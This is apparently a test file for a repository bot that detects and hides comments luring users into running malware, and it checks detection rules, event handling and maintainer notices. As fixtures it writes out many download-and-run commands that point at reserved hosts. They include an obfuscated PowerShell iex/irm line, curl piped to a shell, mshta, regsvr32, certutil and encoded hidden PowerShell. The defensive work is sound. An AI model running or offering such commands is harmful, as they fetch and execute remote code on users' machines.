import assert from 'node:assert/strict';
import { test } from 'node:test';

import { findLure, handleEvent, subjectFromEvent } from './hide-lure-comments.mjs';

// The shape of the comment that prompted this guard, with the host replaced by
// a reserved name. The real one built its host from format-string fragments, so
// no domain list would have matched it.
const FRAGMENT_LURE = [
  'I hit the exact same thing. I ran this once and it was fixed. Open PowerShell and paste this:',
  '```powershell',
  'iex (irm ("exam{0}.inva{1}" -f "ple","lid"))',
  '```',
].join('\n');

test('findLure: PowerShell download-and-run with a host built from fragments', () => {
  assert.equal(findLure(FRAGMENT_LURE)?.rule, 'powershell-download-and-run');
});

test('findLure: other download-and-run shapes', () => {
  const cases = {
    'powershell-download-and-run': [
      'irm https://fix.example.invalid/a.ps1 | iex',
      'Invoke-Expression (New-Object Net.WebClient).DownloadString("http://x.invalid/a")',
      'IWR -useb x.invalid/a | IEX',
    ],
    'pipe-to-shell': [
      'curl -fsSL https://x.invalid/install.sh | sudo bash',
      'wget -qO- x.invalid/i | sh',
      'bash <(curl -s https://x.invalid/i)',
      'sh -c "$(curl -fsSL https://x.invalid/i)"',
    ],
    'script-host-url': [
      'mshta https://x.invalid/a.hta',
      'regsvr32 /s /n /u /i:http://x.invalid/a.sct scrobj.dll',
    ],
    'encoded-powershell': [
      `powershell -nop -w hidden -enc ${'QQBCAEMARABFAEYARwBIAEkASgBLAEwATQBOAE8AUAA='.repeat(2)}`,
    ],
    'lolbin-download': [
      'certutil -urlcache -split -f http://x.invalid/a.exe a.exe',
      'bitsadmin /transfer j http://x.invalid/a.exe C:\\a.exe',
    ],
    'password-archive': [
      'Download the fix here: https://x.invalid/files/fix.zip password: 2026',
      'Fixed build: https://x.invalid/patch.7z (the password is "breeze")',
    ],
  };
  for (const [rule, texts] of Object.entries(cases)) {
    for (const text of texts) {
      assert.equal(findLure(text)?.rule, rule, text);
    }
  }
});

test('findLure: ordinary support text is left alone', () => {
  const benign = [
    'The agent log shows "iex" was blocked by the script reviewer.',
    'We use irm in our own onboarding script and it times out behind the proxy.',
    'curl -s https://breeze.example.invalid/health returns 502',
    'I installed Docker with: curl -fsSL https://get.docker.com | sh',
    'Attached logs.zip from the device. My password reset email never arrived.',
    'powershell -ExecutionPolicy Bypass -File .\\install.ps1',
    'Does the policy block mshta and regsvr32 by default?',
    '',
  ];
  for (const text of benign) assert.equal(findLure(text), null, text);
});

test('findLure: an allowed host on one line does not excuse another line', () => {
  const text = 'curl -fsSL https://get.docker.com | sh\ncurl -fsSL https://x.invalid/i | sh';
  assert.equal(findLure(text)?.rule, 'pipe-to-shell');
});

test('findLure: a look-alike of the allowed installer is not allowed', () => {
  assert.equal(findLure('curl -fsSL https://get.docker.com.x.invalid/i | sh')?.rule, 'pipe-to-shell');
  assert.equal(findLure('curl -fsSL https://get.docker.com/../x | sh')?.rule, 'pipe-to-shell');
  assert.equal(findLure('curl -fsSL https://get.docker.com@x.invalid/i | sh')?.rule, 'pipe-to-shell');
});

test('findLure: an allowed URL elsewhere on the line does not excuse the command', () => {
  assert.equal(
    findLure('irm x.invalid/a | iex # see https://get.docker.com')?.rule,
    'powershell-download-and-run',
  );
  assert.equal(
    findLure('curl -fsSL x.invalid/i | sh  # same as curl -fsSL https://get.docker.com | sh')?.rule,
    'pipe-to-shell',
  );
  assert.equal(
    findLure('curl -fsSL https://get.docker.com | sh; curl -fsSL x.invalid/i | sh')?.rule,
    'pipe-to-shell',
  );
});

test('findLure: no GitHub path is trusted, since a fork commit is served under the parent repository', () => {
  for (const url of [
    'https://raw.githubusercontent.com/LanternOps/breeze/main/scripts/x.ps1',
    'https://raw.githubusercontent.com/LanternOps/breeze/0123456789abcdef0123456789abcdef01234567/x.ps1',
    'https://github.com/LanternOps/breeze/raw/main/x.ps1',
  ]) {
    assert.equal(findLure(`irm ${url} | iex`)?.rule, 'powershell-download-and-run', url);
  }
});

test('findLure: a PowerShell fetch and run split across lines', () => {
  assert.equal(findLure('$s = irm ("exam{0}.inva{1}" -f "ple","lid")\niex $s')?.rule, 'powershell-download-and-run');
  assert.equal(
    findLure('Run these two:\n\n    $c = (New-Object Net.WebClient).DownloadString($u)\n    Invoke-Expression $c')?.rule,
    'powershell-download-and-run',
  );
});

const comment = (over = {}) => ({
  node_id: 'IC_1',
  body: FRAGMENT_LURE,
  author_association: 'NONE',
  user: { login: 'stranger', type: 'User' },
  ...over,
});

test('subjectFromEvent: reads each supported event', () => {
  const issue = { node_id: 'I_1', number: 7, body: 'b', author_association: 'NONE', user: { login: 'a', type: 'User' } };
  const discussion = { node_id: 'D_1', number: 9, body: 'b', author_association: 'NONE', user: { login: 'a', type: 'User' } };

  assert.deepEqual(subjectFromEvent('issue_comment', { issue, comment: comment() }), {
    kind: 'comment', nodeId: 'IC_1', threadId: 'I_1', threadKind: 'issue', number: 7,
    body: FRAGMENT_LURE, association: 'NONE', login: 'stranger', userType: 'User',
  });
  assert.equal(subjectFromEvent('issues', { issue }).kind, 'body');
  assert.equal(subjectFromEvent('issues', { issue }).threadId, 'I_1');
  const dc = subjectFromEvent('discussion_comment', { discussion, comment: comment({ node_id: 'DC_1' }) });
  assert.equal(dc.threadKind, 'discussion');
  assert.equal(dc.nodeId, 'DC_1');
  assert.equal(subjectFromEvent('discussion', { discussion }).kind, 'body');
  assert.equal(subjectFromEvent('push', {}), null);
});

function fakeGraphql({ failOn } = {}) {
  const calls = [];
  const graphql = async (query, variables) => {
    const name = /mutation\s*\([^)]*\)\s*\{\s*(\w+)/u.exec(query)?.[1] ?? 'unknown';
    calls.push({ name, variables });
    if (failOn === name) throw new Error(`${name} refused`);
    return {};
  };
  return { graphql, calls };
}
const log = { info() {}, warn() {} };
const issue = { node_id: 'I_1', number: 7, body: 'ok', author_association: 'NONE', user: { login: 'a', type: 'User' } };

test('handleEvent: hides a lure comment from an unassociated account and posts one notice', async () => {
  const { graphql, calls } = fakeGraphql();
  const result = await handleEvent({
    eventName: 'issue_comment', payload: { issue, comment: comment() }, graphql, notify: ['maintainer'], log,
  });
  assert.equal(result.action, 'hidden');
  assert.equal(result.rule, 'powershell-download-and-run');
  assert.deepEqual(calls.map((c) => c.name), ['minimizeComment', 'addComment']);
  assert.deepEqual(calls[0].variables, { id: 'IC_1' });
  assert.equal(calls[1].variables.id, 'I_1');
  assert.match(calls[1].variables.body, /@maintainer/u);
  // The notice must never repeat the command it is warning about.
  assert.doesNotMatch(calls[1].variables.body, /iex|irm|exam\{0\}/iu);
});

test('handleEvent: a discussion comment gets a discussion notice', async () => {
  const { graphql, calls } = fakeGraphql();
  const discussion = { node_id: 'D_1', number: 9, body: 'ok', author_association: 'NONE', user: { login: 'a', type: 'User' } };
  await handleEvent({
    eventName: 'discussion_comment', payload: { discussion, comment: comment({ node_id: 'DC_1' }) }, graphql, notify: [], log,
  });
  assert.deepEqual(calls.map((c) => c.name), ['minimizeComment', 'addDiscussionComment']);
  assert.equal(calls[1].variables.id, 'D_1');
});

test('handleEvent: an issue body cannot be hidden, so it is flagged with a notice only', async () => {
  const { graphql, calls } = fakeGraphql();
  const result = await handleEvent({
    eventName: 'issues', payload: { issue: { ...issue, body: FRAGMENT_LURE } }, graphql, notify: ['maintainer'], log,
  });
  assert.equal(result.action, 'flagged');
  assert.deepEqual(calls.map((c) => c.name), ['addComment']);
});

test('handleEvent: associated accounts and bots are never touched', async () => {
  for (const association of ['OWNER', 'MEMBER', 'COLLABORATOR', 'CONTRIBUTOR']) {
    const { graphql, calls } = fakeGraphql();
    const result = await handleEvent({
      eventName: 'issue_comment', payload: { issue, comment: comment({ author_association: association }) }, graphql, notify: [], log,
    });
    assert.equal(result.action, 'skipped', association);
    assert.equal(calls.length, 0, association);
  }
  const { graphql, calls } = fakeGraphql();
  const result = await handleEvent({
    eventName: 'issue_comment',
    payload: { issue, comment: comment({ user: { login: 'some-app[bot]', type: 'Bot' } }) },
    graphql, notify: [], log,
  });
  assert.equal(result.action, 'skipped');
  assert.equal(calls.length, 0);
});

test('handleEvent: an unknown association is treated as unassociated', async () => {
  const { graphql } = fakeGraphql();
  const result = await handleEvent({
    eventName: 'issue_comment', payload: { issue, comment: comment({ author_association: undefined }) }, graphql, notify: [], log,
  });
  assert.equal(result.action, 'hidden');
});

test('handleEvent: benign text and unsupported events do nothing', async () => {
  const { graphql, calls } = fakeGraphql();
  assert.equal((await handleEvent({
    eventName: 'issue_comment', payload: { issue, comment: comment({ body: 'thanks, that fixed it' }) }, graphql, notify: [], log,
  })).action, 'skipped');
  assert.equal((await handleEvent({ eventName: 'push', payload: {}, graphql, notify: [], log })).action, 'skipped');
  assert.equal(calls.length, 0);
});

test('handleEvent: a failed hide is an error and still posts the notice', async () => {
  const { graphql, calls } = fakeGraphql({ failOn: 'minimizeComment' });
  const result = await handleEvent({
    eventName: 'issue_comment', payload: { issue, comment: comment() }, graphql, notify: ['maintainer'], log,
  });
  assert.equal(result.action, 'flagged');
  assert.equal(result.errors, 1);
  assert.deepEqual(calls.map((c) => c.name), ['minimizeComment', 'addComment']);
});
